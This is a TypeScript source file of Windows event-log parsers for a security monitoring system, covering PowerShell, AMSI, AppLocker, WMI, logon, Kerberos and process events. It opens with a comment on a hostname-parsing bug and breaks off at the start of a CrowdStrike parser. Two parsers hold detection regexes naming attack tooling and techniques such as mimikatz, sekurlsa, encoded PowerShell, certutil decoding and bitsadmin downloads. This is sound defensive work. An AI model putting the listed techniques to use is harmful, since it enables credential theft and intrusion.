// `Hostname`, not `Computer`, and none of these 15 parsers read it, so an entire
// NXLog-shipped estate arrived with `hostname` NULL on every Sysmon, logon,
// process-create, service-install, scheduled-task, AMSI, AppLocker and BitLocker
// event. That is not a cosmetic gap: `hostname` is a GROUPING entity, so a
// threshold rule counting events per host cannot fill a window whose group key
// is null — those rules were enabled and could not fire — and `source` fell back
// to a literal, collapsing the whole fleet into one bucket.
//
// The gate that exists to catch precisely this ("every Windows computer read
// also accepts NXLog's Hostname") reported zero blind reads while all 16 sat
// here, because it matched source text with `\bComputer` and the `\b` escape's
// own `b` — a word character — sits immediately before the word in a regex
// literal, so the boundary never held. It also read only a declaration's FIRST
// line, so a chained read that picked up Hostname on line two counted as blind.
// Both are fixed in the gate; these are the reads it was supposed to be
// policing. Computer stays first so a record carrying both prefers Windows' own
// field.

// Windows PowerShell Script Block Logging (EventID 4103/4104/4105/4106) syslog text
//   EventID=4104 Computer=HOST01 ScriptBlockText=<base64 or powershell code>
export function parseWindowsPowerShell(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bEventID[=:\s]+\d+/i.test(line)) return null;
  const eidStr = line.match(/\bEventID[=:\s]+(\d+)/i)?.[1];
  if (!eidStr) return null;
  const eid = Number(eidStr);
  if (![4103, 4104, 4105, 4106].includes(eid)) return null;
  const computer = line.match(/\bComputer(?:Name)?[=:\s]+([^\s,;<>]+)/i)?.[1]
    ?? line.match(/\bHostname[=:\s]+([^\s,;<>]+)/i)?.[1];
  const scriptBlock = line.match(/\bScriptBlockText[=:\s]+(.+?)(?:\s+ScriptBlockId=|$)/i)?.[1]?.trim();
  const scriptId = line.match(/\bScriptBlockId[=:\s]+([^\s,;<>]+)/i)?.[1];
  const user = line.match(/\b(?:SubjectUserName|UserId)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const path = line.match(/\bPath[=:\s]+([^\s,;<>]+)/i)?.[1];
  const time = line.match(/\bTimeCreated[=:\s]+(\S+)/i)?.[1];
  const isSuspicious = scriptBlock && /invoke-expression|iex\s|download|net\.webclient|start-process.*bypass|encodedcommand|-enc\s|mimikatz|sekurlsa|invoke-mimikatz|get-credential|add-type.*dll|reflection\.assembly|bypass.*executionpolicy/i.test(scriptBlock);
  return {
    timestamp: time ? vendorTime(time) : new Date(),
    source: "windows",
    level: isSuspicious ? "error" : "warn",
    category: "process",
    message: `[EventID ${eid}] PowerShell script block${path ? ` path=${path}` : ""}${scriptBlock ? ` script=${scriptBlock.substring(0, 100)}` : ""}${isSuspicious ? " [SUSPICIOUS]" : ""}`,
    user: safeUser(user),
    hostname: computer,
    rawLine: line,
    parserUsed: "win-powershell",
  };
}

// Windows AMSI (Antimalware Scan Interface) detection syslog (EventID 1116 in AMSI provider)
//   EventID=1116 ContentName=Trojan:Script/... Content=<script> ScanResult=1 Computer=HOST01
export function parseWindowsAMSI(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bEventID[=:\s]+\d+/i.test(line)) return null;
  const eidStr = line.match(/\bEventID[=:\s]+(\d+)/i)?.[1];
  if (!eidStr) return null;
  const eid = Number(eidStr);
  if (![1116, 1117, 1118, 1119, 1120].includes(eid)) return null;
  if (!/amsi|ContentName=|ScanResult=|antimalware.*scan/i.test(line)) return null;
  const computer = line.match(/\bComputer(?:Name)?[=:\s]+([^\s,;<>]+)/i)?.[1]
    ?? line.match(/\bHostname[=:\s]+([^\s,;<>]+)/i)?.[1];
  const contentName = line.match(/\bContentName[=:\s]+([^\s,;<>]+)/i)?.[1];
  const scanResult = line.match(/\bScanResult[=:\s]+(\d+)/i)?.[1];
  const provider = line.match(/\bProviderName[=:\s]+([^\s,;<>]+)/i)?.[1];
  const time = line.match(/\bTimeCreated[=:\s]+(\S+)/i)?.[1];
  const isBlocked = scanResult === "1";
  return {
    timestamp: time ? vendorTime(time) : new Date(),
    source: "windows",
    level: isBlocked ? "error" : "warn",
    category: "endpoint",
    message: `[EventID ${eid}] AMSI detection: ${contentName ?? "unknown"} result=${scanResult ?? "?"} provider=${provider ?? "?"}`,
    hostname: computer,
    action: isBlocked ? "block" : "detect",
    rawLine: line,
    parserUsed: "win-amsi",
  };
}

// Windows AppLocker application control syslog (EventID 8003/8004/8006/8007)
//   EventID=8004 PolicyName=EXE Computer=HOST01 TargetUser=DOMAIN\user FilePath=C:\...
export function parseWindowsAppLocker(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bEventID[=:\s]+\d+/i.test(line)) return null;
  const eidStr = line.match(/\bEventID[=:\s]+(\d+)/i)?.[1];
  if (!eidStr) return null;
  const eid = Number(eidStr);
  if (![8003, 8004, 8006, 8007, 8022, 8025].includes(eid)) return null;
  const computer = line.match(/\bComputer(?:Name)?[=:\s]+([^\s,;<>]+)/i)?.[1]
    ?? line.match(/\bHostname[=:\s]+([^\s,;<>]+)/i)?.[1];
  const filePath = line.match(/\b(?:FilePath|PackageName)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const policyName = _kvqLoose(line, "PolicyName", "RuleCollection");
  const user = line.match(/\b(?:TargetUser|SubjectUserName|UserName)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const fqbn = line.match(/\bFqbn[=:\s]+([^\s,;<>]+)/i)?.[1];
  const time = line.match(/\bTimeCreated[=:\s]+(\S+)/i)?.[1];
  const isBlocked = [8004, 8007, 8025].includes(eid);
  return {
    timestamp: time ? vendorTime(time) : new Date(),
    source: "windows",
    level: isBlocked ? "warn" : "info",
    category: "process",
    message: `[EventID ${eid}] AppLocker ${isBlocked ? "BLOCKED" : "audited"}: ${filePath ?? fqbn ?? "?"} policy=${policyName ?? "?"} user=${user ?? "?"}`,
    user: safeUser(user),
    hostname: computer,
    action: isBlocked ? "block" : "allow",
    rawLine: line,
    parserUsed: "win-applocker",
  };
}

// Windows BitLocker Drive Encryption event syslog (EventID 768/769/770/784/785)
//   EventID=784 VolumeMountPoint=C: KeyProtectorType=RecoveryPassword Computer=HOST01
export function parseWindowsBitLocker(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bEventID[=:\s]+\d+/i.test(line)) return null;
  const eidStr = line.match(/\bEventID[=:\s]+(\d+)/i)?.[1];
  if (!eidStr) return null;
  const eid = Number(eidStr);
  const BL_EIDS = new Set([768,769,770,771,772,773,774,775,776,780,781,782,783,784,785,786,787,788,789,790,791,792,793]);
  if (!BL_EIDS.has(eid)) return null;
  if (!/bitlocker|BitLocker|VolumeMountPoint=|KeyProtector|FveVolume/i.test(line)) return null;
  const computer = line.match(/\bComputer(?:Name)?[=:\s]+([^\s,;<>]+)/i)?.[1]
    ?? line.match(/\bHostname[=:\s]+([^\s,;<>]+)/i)?.[1];
  const volume = line.match(/\b(?:VolumeMountPoint|Volume)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const keyProtector = line.match(/\bKeyProtectorType[=:\s]+([^\s,;<>]+)/i)?.[1];
  const time = line.match(/\bTimeCreated[=:\s]+(\S+)/i)?.[1];
  const isAlert = [768, 769, 779, 780].includes(eid);
  return {
    timestamp: time ? vendorTime(time) : new Date(),
    source: "windows",
    level: isAlert ? "warn" : "info",
    category: "system",
    message: `[EventID ${eid}] BitLocker event${volume ? ` volume=${volume}` : ""}${keyProtector ? ` protector=${keyProtector}` : ""}`,
    hostname: computer,
    rawLine: line,
    parserUsed: "win-bitlocker",
  };
}

// Windows WMI activity / subscription events (EventID 19/20/21 - persistence indicator)
//   EventID=19 Namespace=root\subscription Operation=WMI ActivityId=... Consumer=CommandLineEvent
export function parseWindowsWMI(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bEventID[=:\s]+\d+/i.test(line)) return null;
  const eidStr = line.match(/\bEventID[=:\s]+(\d+)/i)?.[1];
  if (!eidStr) return null;
  const eid = Number(eidStr);
  const WMI_EIDS = new Set([19, 20, 21, 5857, 5858, 5859, 5860, 5861]);
  if (!WMI_EIDS.has(eid)) return null;
  if (!/wmi|WMI|root.subscription|ConsumerName=|Consumer=/i.test(line)) return null;
  const computer = line.match(/\bComputer(?:Name)?[=:\s]+([^\s,;<>]+)/i)?.[1]
    ?? line.match(/\bHostname[=:\s]+([^\s,;<>]+)/i)?.[1];
  const consumer = line.match(/\b(?:ConsumerName|Consumer)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const namespace = line.match(/\bNamespace[=:\s]+([^\s,;<>]+)/i)?.[1];
  const query = line.match(/\bQuery[=:\s]+(.+?)(?:\s+\w+=|$)/i)?.[1]?.trim();
  const time = line.match(/\bTimeCreated[=:\s]+(\S+)/i)?.[1];
  const isPersist = [19, 20, 21, 5861].includes(eid);
  return {
    timestamp: time ? vendorTime(time) : new Date(),
    source: "windows",
    level: isPersist ? "error" : "warn",
    category: isPersist ? "persistence" : "system",
    message: `[EventID ${eid}] WMI ${isPersist ? "subscription (PERSISTENCE)" : "activity"}${namespace ? ` ns=${namespace}` : ""}${consumer ? ` consumer=${consumer}` : ""}${query ? ` query=${query.substring(0, 80)}` : ""}`,
    hostname: computer,
    rawLine: line,
    parserUsed: "win-wmi",
  };
}

// Microsoft SCCM / Configuration Manager client log (syslog text)
//   SCCM: CcmMessaging: Outgoing message ... PackageID=ABC00001 ProgramID=...
export function parseSCCM(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/sccm|SCCM|configmgr|ConfigMgr|CcmExec|CcmMessaging|SMS_EXECUTIVE|SMSCM/i.test(line)) return null;
  if (!/PackageID=|DeploymentID=|ContentID=|PolicyAgentID=|CcmMessaging|SMSCM/i.test(line)) return null;
  const packageId = line.match(/\bPackageID[=:\s]+([^\s,;<>]+)/i)?.[1];
  const deploymentId = line.match(/\bDeploymentID[=:\s]+([^\s,;<>]+)/i)?.[1];
  const contentId = line.match(/\bContentID[=:\s]+([^\s,;<>]+)/i)?.[1];
  const computer = line.match(/\b(?:Computer|ClientName|Hostname)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const severity = line.match(/\bSeverity[=:\s]+([^\s,;<>]+)/i)?.[1];
  const level: "error" | "warn" | "info" = /error|critical/i.test(severity ?? "") ? "error" : /warn/i.test(severity ?? "") ? "warn" : "info";
  return {
    timestamp: new Date(),
    source: "sccm",
    level,
    category: "system",
    message: `SCCM: ${deploymentId ?? packageId ?? contentId ?? "event"} ${line.substring(0, 100)}`,
    hostname: computer,
    rawLine: line,
    parserUsed: "sccm",
  };
}

// Windows Server Update Services (WSUS) event syslog text
//   WSUS: approved ApprovedUpdates=12 DeclinedUpdates=3 NotApprovedUpdates=5
export function parseWSUS(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/wsus|WSUS|SoftwareDistribution|wuauserv|Windows Update|WindowsUpdate/i.test(line)) return null;
  if (!/ApprovedUpdates=|UpdateID=|ClientId=|TargetGroupId=|superseded/i.test(line)) return null;
  const updateId = line.match(/\bUpdateID[=:\s]+([^\s,;<>]+)/i)?.[1];
  const clientId = line.match(/\bClientId[=:\s]+([^\s,;<>]+)/i)?.[1];
  const approved = line.match(/\bApprovedUpdates[=:\s]+(\d+)/i)?.[1];
  const severity = line.match(/\bSeverity[=:\s]+([^\s,;<>]+)/i)?.[1];
  const computer = line.match(/\b(?:Computer|ClientName|Hostname)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const level: "error" | "warn" | "info" = /error|fail/i.test(severity ?? "") ? "error" : "info";
  return {
    timestamp: new Date(),
    source: "wsus",
    level,
    category: "system",
    message: `WSUS: ${updateId ? `update=${updateId}` : approved ? `approved=${approved}` : "event"} ${clientId ? `client=${clientId}` : ""}`,
    hostname: computer,
    rawLine: line,
    parserUsed: "wsus",
  };
}

// Windows Remote Desktop Services (RDS/Terminal Services) event log (syslog text)
//   RDS: EventID=4778 Computer=RDSH01 SessionName=RDP-Tcp AccountName=user IpAddress=1.2.3.4
export function parseWindowsRDS(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bRDS|TerminalServices|Remote Desktop Services|TSClient|TermServDevices/i.test(line)) return null;
  if (!/SessionName=|ClientName=|RDP-Tcp|Remote Desktop|EventID=/i.test(line)) return null;
  const eidStr = line.match(/\bEventID[=:\s]+(\d+)/i)?.[1];
  const sessionName = line.match(/\bSessionName[=:\s]+([^\s,;<>]+)/i)?.[1];
  const clientName = line.match(/\b(?:ClientName|ClientAddress)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const account = line.match(/\b(?:AccountName|TargetUserName)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const ipAddr = line.match(/\b(?:IpAddress|ClientIP)[=:\s]+([\d.a-fA-F:]+)/i)?.[1];
  const computer = line.match(/\bComputer(?:Name)?[=:\s]+([^\s,;<>]+)/i)?.[1]
    ?? line.match(/\bHostname[=:\s]+([^\s,;<>]+)/i)?.[1];
  const time = line.match(/\bTimeCreated[=:\s]+(\S+)/i)?.[1];
  const evt = eidStr ? WIN_EVENT_MAP[eidStr] : undefined;
  return {
    timestamp: time ? vendorTime(time) : new Date(),
    source: "windows-rds",
    level: evt?.level ?? "info",
    category: "authentication",
    message: `RDS session${eidStr ? ` [EventID ${eidStr}]` : ""}${account ? ` user=${account}` : ""}${sessionName ? ` session=${sessionName}` : ""}${ipAddr ? ` src=${ipAddr}` : ""}${clientName ? ` client=${clientName}` : ""}`,
    // ClientName is the client machine's NetBIOS *host name*, not an IP — it must not
    // fall back into the IP-typed sourceIp (EventID 4778 reconnects routinely carry
    // ClientName with no IpAddress). Keep sourceIp IP-only; the client hostname is
    // preserved in the message above.
    sourceIp: safeIp(ipAddr),
    user: safeUser(account),
    hostname: computer ?? clientName,
    rawLine: line,
    parserUsed: "win-rds",
  };
}

// ── Batch 28 — Windows Security Event Log specialized parsers ────────────────

// Windows Logon / Logoff security event (4624/4625/4648/4740 etc.) KV / XML text
//   Format: EventID=4625 TargetUserName=john TargetDomainName=CORP IpAddress=1.2.3.4 LogonType=3
export function parseWinSecurityLogon(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bEventID[=:\s]+\d+/i.test(line) && !/<EventID>\d+<\/EventID>/.test(line)) return null;
  const eidStr = (line.match(/\bEventID[=:\s]+(\d+)/i) ?? line.match(/<EventID>(\d+)<\/EventID>/))?.[1];
  if (!eidStr) return null;
  const eid = Number(eidStr);
  const LOGON_EIDS = new Set([4624, 4625, 4626, 4627, 4634, 4647, 4648, 4649, 4675,
    4778, 4779, 4800, 4801, 4802, 4803, 4964, 5378, 5632, 5633]);
  if (!LOGON_EIDS.has(eid)) return null;
  const computer = line.match(/\bComputer(?:Name)?[=:\s]+([^\s,;<>]+)/i)?.[1]
    ?? line.match(/\bHostname[=:\s]+([^\s,;<>]+)/i)?.[1];
  const targetUser = line.match(/\bTargetUserName[=:\s]+([^\s,;<>]+)/i)?.[1]
    ?? line.match(/\bAccount Name[:\s]+([^\s,;<>]+)/i)?.[1];
  const subjectUser = line.match(/\bSubjectUserName[=:\s]+([^\s,;<>]+)/i)?.[1];
  const domain = line.match(/\bTargetDomainName[=:\s]+([^\s,;<>]+)/i)?.[1];
  const logonType = line.match(/\bLogonType[=:\s]+(\d+)/i)?.[1];
  const srcIp = line.match(/\b(?:IpAddress|SourceAddress|WorkstationName)[=:\s]+([\d.a-fA-F:]+)/i)?.[1];
  const status = line.match(/\bStatus[=:\s]+(0x[0-9a-fA-F]+|\w+)/i)?.[1];
  const time = line.match(/\bTimeCreated[=:\s]+(\S+)/i)?.[1];
  const evt = WIN_EVENT_MAP[eidStr] ?? { level: "info" as const, category: "authentication", desc: "" };
  const userStr = targetUser ?? subjectUser;
  const fullUser = domain && userStr ? `${domain}\\${userStr}` : userStr;
  return {
    timestamp: time ? vendorTime(time) : new Date(),
    source: "windows",
    level: evt.level,
    category: evt.category,
    message: `[EventID ${eid}] ${evt.desc}${userStr ? ` — user=${fullUser}` : ""}${logonType ? ` logonType=${logonType}` : ""}${status ? ` status=${status}` : ""}`,
    sourceIp: safeIp(srcIp),
    user: safeUser(fullUser),
    hostname: computer,
    action: eid === 4625 ? "deny" : "allow",
    rawLine: line,
    parserUsed: "win-security-logon",
  };
}

// Windows Account Management security events (4720-4799 range) KV / XML text
export function parseWinAccountManagement(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bEventID[=:\s]+\d+/i.test(line) && !/<EventID>\d+<\/EventID>/.test(line)) return null;
  const eidStr = (line.match(/\bEventID[=:\s]+(\d+)/i) ?? line.match(/<EventID>(\d+)<\/EventID>/))?.[1];
  if (!eidStr) return null;
  const eid = Number(eidStr);
  const ACCT_EIDS = new Set([4720,4722,4723,4724,4725,4726,4727,4728,4729,4730,4731,4732,4733,4734,
    4735,4737,4738,4740,4754,4755,4756,4757,4758,4764,4765,4766,4767,4780,4781,4783,4784,4785,4786,
    4787,4788,4789,4790,4791,4792,4794,4797,4798,4799,4830]);
  if (!ACCT_EIDS.has(eid)) return null;
  const computer = line.match(/\bComputer(?:Name)?[=:\s]+([^\s,;<>]+)/i)?.[1]
    ?? line.match(/\bHostname[=:\s]+([^\s,;<>]+)/i)?.[1];
  const targetUser = line.match(/\bTargetUserName[=:\s]+([^\s,;<>]+)/i)?.[1];
  const subjectUser = line.match(/\bSubjectUserName[=:\s]+([^\s,;<>]+)/i)?.[1];
  const targetDomain = line.match(/\bTargetDomainName[=:\s]+([^\s,;<>]+)/i)?.[1];
  const groupName = line.match(/\b(?:TargetUserName|GroupName|MemberName)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const time = line.match(/\bTimeCreated[=:\s]+(\S+)/i)?.[1];
  const evt = WIN_EVENT_MAP[eidStr] ?? { level: "warn" as const, category: "account_management", desc: "" };
  const actorUser = subjectUser ?? "unknown";
  const targetDisplay = targetDomain ? `${targetDomain}\\${targetUser ?? "?"}` : (targetUser ?? groupName ?? "?");
  return {
    timestamp: time ? vendorTime(time) : new Date(),
    source: "windows",
    level: evt.level,
    category: evt.category,
    message: `[EventID ${eid}] ${evt.desc} — target=${targetDisplay} by=${actorUser}`,
    user: safeUser(targetUser ?? subjectUser),
    hostname: computer,
    action: "allow",
    rawLine: line,
    parserUsed: "win-account-mgmt",
  };
}

// Windows Kerberos / NTLM authentication events (4768-4777, 4821-4825) KV / XML text
export function parseWinKerberosNTLM(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bEventID[=:\s]+\d+/i.test(line) && !/<EventID>\d+<\/EventID>/.test(line)) return null;
  const eidStr = (line.match(/\bEventID[=:\s]+(\d+)/i) ?? line.match(/<EventID>(\d+)<\/EventID>/))?.[1];
  if (!eidStr) return null;
  const eid = Number(eidStr);
  const KERB_EIDS = new Set([4768,4769,4770,4771,4774,4775,4776,4777,4821,4822,4823,4824,4825]);
  if (!KERB_EIDS.has(eid)) return null;
  const computer = line.match(/\bComputer(?:Name)?[=:\s]+([^\s,;<>]+)/i)?.[1]
    ?? line.match(/\bHostname[=:\s]+([^\s,;<>]+)/i)?.[1];
  const clientName = line.match(/\b(?:TargetUserName|ClientName|AccountName|Account Name)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const clientAddr = line.match(/\b(?:IpAddress|ClientAddress|SourceAddress)[=:\s]+([\d.a-fA-F:]+)/i)?.[1];
  const serviceName = line.match(/\b(?:ServiceName|TargetServerName)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const failureCode = line.match(/\b(?:Status|FailureCode|TicketEncryptionType)[=:\s]+(0x[0-9a-fA-F]+|\w+)/i)?.[1];
  const time = line.match(/\bTimeCreated[=:\s]+(\S+)/i)?.[1];
  const evt = WIN_EVENT_MAP[eidStr] ?? { level: "info" as const, category: "authentication", desc: "" };
  const isFail = [4771,4775,4777,4821,4822,4823,4824,4825].includes(eid);
  return {
    timestamp: time ? vendorTime(time) : new Date(),
    source: "windows",
    level: evt.level,
    category: evt.category,
    message: `[EventID ${eid}] ${evt.desc}${clientName ? ` — account=${clientName}` : ""}${serviceName ? ` service=${serviceName}` : ""}${failureCode ? ` code=${failureCode}` : ""}`,
    sourceIp: safeIp(clientAddr),
    user: safeUser(clientName),
    hostname: computer,
    action: isFail ? "deny" : "allow",
    rawLine: line,
    parserUsed: "win-kerberos-ntlm",
  };
}

// Windows Object Access events (4656-4663, 5140-5145, 5146-5149) KV / XML text
export function parseWinObjectAccess(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bEventID[=:\s]+\d+/i.test(line) && !/<EventID>\d+<\/EventID>/.test(line)) return null;
  const eidStr = (line.match(/\bEventID[=:\s]+(\d+)/i) ?? line.match(/<EventID>(\d+)<\/EventID>/))?.[1];
  if (!eidStr) return null;
  const eid = Number(eidStr);
  const OBJ_EIDS = new Set([4656,4657,4658,4659,4660,4663,4671,4691,
    5140,5142,5143,5144,5145,5146,5147,5148,5149,5168]);
  if (!OBJ_EIDS.has(eid)) return null;
  const computer = line.match(/\bComputer(?:Name)?[=:\s]+([^\s,;<>]+)/i)?.[1]
    ?? line.match(/\bHostname[=:\s]+([^\s,;<>]+)/i)?.[1];
  const objectName = _kvqLoose(line, "ObjectName", "ShareName", "ObjectPath");
  const objectType = line.match(/\bObjectType[=:\s]+([^\s,;<>]+)/i)?.[1];
  const subjectUser = line.match(/\b(?:SubjectUserName|AccountName)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const ipAddr = line.match(/\b(?:IpAddress|SourceAddress)[=:\s]+([\d.a-fA-F:]+)/i)?.[1];
  const accesses = line.match(/\bAccessMask[=:\s]+(0x[0-9a-fA-F]+|\w+)/i)?.[1];
  const time = line.match(/\bTimeCreated[=:\s]+(\S+)/i)?.[1];
  const evt = WIN_EVENT_MAP[eidStr] ?? { level: "info" as const, category: "object_access", desc: "" };
  return {
    timestamp: time ? vendorTime(time) : new Date(),
    source: "windows",
    level: evt.level,
    category: evt.category,
    message: `[EventID ${eid}] ${evt.desc}${objectName ? ` — object=${objectName}` : ""}${objectType ? ` type=${objectType}` : ""}${subjectUser ? ` user=${subjectUser}` : ""}${accesses ? ` access=${accesses}` : ""}`,
    sourceIp: safeIp(ipAddr),
    user: safeUser(subjectUser),
    hostname: computer,
    rawLine: line,
    parserUsed: "win-object-access",
  };
}

// Windows Policy Change events (4700-4719, 4865-4912, 4944-4958, 6144-6145) KV / XML text
export function parseWinPolicyChange(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bEventID[=:\s]+\d+/i.test(line) && !/<EventID>\d+<\/EventID>/.test(line)) return null;
  const eidStr = (line.match(/\bEventID[=:\s]+(\d+)/i) ?? line.match(/<EventID>(\d+)<\/EventID>/))?.[1];
  if (!eidStr) return null;
  const eid = Number(eidStr);
  const POL_EIDS = new Set([4670,4703,4704,4705,4706,4707,4713,4714,4715,4716,4717,4718,4719,
    4817,4819,4826,4865,4866,4867,4902,4904,4905,4906,4907,4908,4911,4912,4913,
    4944,4945,4946,4947,4948,4949,4950,4951,4952,4954,4956,4957,4958,
    5447,6144,6145]);
  if (!POL_EIDS.has(eid)) return null;
  const computer = line.match(/\bComputer(?:Name)?[=:\s]+([^\s,;<>]+)/i)?.[1]
    ?? line.match(/\bHostname[=:\s]+([^\s,;<>]+)/i)?.[1];
  const subjectUser = line.match(/\b(?:SubjectUserName|AccountName)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const ruleName = _kvqLoose(line, "RuleName", "TaskName", "PolicyName", "ObjectName");
  const time = line.match(/\bTimeCreated[=:\s]+(\S+)/i)?.[1];
  const evt = WIN_EVENT_MAP[eidStr] ?? { level: "warn" as const, category: "policy_change", desc: "" };
  return {
    timestamp: time ? vendorTime(time) : new Date(),
    source: "windows",
    level: evt.level,
    category: evt.category,
    message: `[EventID ${eid}] ${evt.desc}${ruleName ? ` — item=${ruleName}` : ""}${subjectUser ? ` by=${subjectUser}` : ""}`,
    user: safeUser(subjectUser),
    hostname: computer,
    rawLine: line,
    parserUsed: "win-policy-change",
  };
}

// Windows Privilege Use events (4672-4674) KV / XML text
export function parseWinPrivilegeUse(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bEventID[=:\s]+\d+/i.test(line) && !/<EventID>\d+<\/EventID>/.test(line)) return null;
  const eidStr = (line.match(/\bEventID[=:\s]+(\d+)/i) ?? line.match(/<EventID>(\d+)<\/EventID>/))?.[1];
  if (!eidStr) return null;
  const eid = Number(eidStr);
  if (![4672, 4673, 4674].includes(eid)) return null;
  const computer = line.match(/\bComputer(?:Name)?[=:\s]+([^\s,;<>]+)/i)?.[1]
    ?? line.match(/\bHostname[=:\s]+([^\s,;<>]+)/i)?.[1];
  const subjectUser = line.match(/\b(?:SubjectUserName|AccountName)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const privileges = line.match(/\bPrivilegeList[=:\s]+([^\r\n;]+)/i)?.[1]?.trim();
  const serviceName = _kvqLoose(line, "ObjectName");
  const time = line.match(/\bTimeCreated[=:\s]+(\S+)/i)?.[1];
  const evt = WIN_EVENT_MAP[eidStr] ?? { level: "warn" as const, category: "privilege", desc: "" };
  return {
    timestamp: time ? vendorTime(time) : new Date(),
    source: "windows",
    level: evt.level,
    category: evt.category,
    message: `[EventID ${eid}] ${evt.desc}${subjectUser ? ` — user=${subjectUser}` : ""}${privileges ? ` privileges=${privileges}` : ""}${serviceName ? ` service=${serviceName}` : ""}`,
    user: safeUser(subjectUser),
    hostname: computer,
    rawLine: line,
    parserUsed: "win-privilege-use",
  };
}

// Windows Firewall audit events (4944-4958, 5024-5037, 5146-5149, 5447) KV / XML text
export function parseWinFirewallAudit(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bEventID[=:\s]+\d+/i.test(line) && !/<EventID>\d+<\/EventID>/.test(line)) return null;
  const eidStr = (line.match(/\bEventID[=:\s]+(\d+)/i) ?? line.match(/<EventID>(\d+)<\/EventID>/))?.[1];
  if (!eidStr) return null;
  const eid = Number(eidStr);
  const FW_EIDS = new Set([4944,4945,4946,4947,4948,4949,4950,4951,4952,4954,4956,4957,4958,
    5024,5025,5027,5028,5029,5030,5032,5033,5034,5035,5037,5146,5147,5148,5149,5447]);
  if (!FW_EIDS.has(eid)) return null;
  const computer = line.match(/\bComputer(?:Name)?[=:\s]+([^\s,;<>]+)/i)?.[1]
    ?? line.match(/\bHostname[=:\s]+([^\s,;<>]+)/i)?.[1];
  const ruleName = _kvqLoose(line, "RuleName", "RuleId", "FilterName");
  const profile = line.match(/\b(?:ProfileChanged|ActiveProfile|Profile)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const srcIp = line.match(/\b(?:SourceAddress|SrcAddress|IpAddress)[=:\s]+([\d.a-fA-F:]+)/i)?.[1];
  const time = line.match(/\bTimeCreated[=:\s]+(\S+)/i)?.[1];
  const evt = WIN_EVENT_MAP[eidStr] ?? { level: "info" as const, category: "firewall", desc: "" };
  return {
    timestamp: time ? vendorTime(time) : new Date(),
    source: "windows",
    level: evt.level,
    category: evt.category,
    message: `[EventID ${eid}] ${evt.desc}${ruleName ? ` — rule=${ruleName}` : ""}${profile ? ` profile=${profile}` : ""}`,
    sourceIp: safeIp(srcIp),
    hostname: computer,
    rawLine: line,
    parserUsed: "win-firewall-audit",
  };
}

// Windows Process Tracking events (4688, 4689, 4696) — rich command-line extraction
export function parseWinProcessEvent(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bEventID[=:\s]+\d+/i.test(line) && !/<EventID>\d+<\/EventID>/.test(line)) return null;
  const eidStr = (line.match(/\bEventID[=:\s]+(\d+)/i) ?? line.match(/<EventID>(\d+)<\/EventID>/))?.[1];
  if (!eidStr) return null;
  const eid = Number(eidStr);
  if (![4688, 4689, 4696].includes(eid)) return null;
  const computer = line.match(/\bComputer(?:Name)?[=:\s]+([^\s,;<>]+)/i)?.[1]
    ?? line.match(/\bHostname[=:\s]+([^\s,;<>]+)/i)?.[1];
  const newProcess = line.match(/\b(?:NewProcessName|ProcessName)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const cmdLine = line.match(/\bCommandLine[=:\s]+(.+?)(?:\s+SubjectUserName=|$)/i)?.[1]?.trim();
  const subjectUser = line.match(/\b(?:SubjectUserName|CreatorUserName)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const parentProcess = line.match(/\b(?:ParentProcessName|ParentProcessId)[=:\s]+([^\s,;<>]+)/i)?.[1];
  const pid = line.match(/\bNewProcessId[=:\s]+(0x[0-9a-fA-F]+|\d+)/i)?.[1];
  const time = line.match(/\bTimeCreated[=:\s]+(\S+)/i)?.[1];
  const evt = WIN_EVENT_MAP[eidStr] ?? { level: "info" as const, category: "process", desc: "" };
  const isSuspicious = cmdLine && /powershell.*-enc|-encodedcommand|cmd.*\/c.*\/c|wscript|cscript|mshta|regsvr32|rundll32|certutil.*-decode|bitsadmin/i.test(cmdLine);
  return {
    timestamp: time ? vendorTime(time) : new Date(),
    source: "windows",
    level: isSuspicious ? "warn" : evt.level,
    category: evt.category,
    message: `[EventID ${eid}] ${evt.desc}${newProcess ? ` — process=${newProcess}` : ""}${subjectUser ? ` user=${subjectUser}` : ""}${cmdLine ? ` cmd=${cmdLine.substring(0, 120)}` : ""}`,
    user: safeUser(subjectUser),
    hostname: computer,
    rawLine: line,
    parserUsed: "win-process-event",
  };
}

// ── Batch 26 — Endpoint Security (CrowdStrike, Palo Cortex XDR, McAfee/Trellix, etc.) ──

// CrowdStrike Falcon Streaming API / Falcon Data Replicator syslog event
//   crowdstrike: aid=... event_simpleName=ProcessRollup2|DnsRequest|NetworkConnect...
//   ComputerName=... UserName=... FileName=... CommandLine=...
export function parseCrowdStrikeFalcon(line: string): NormalizedLog | null {
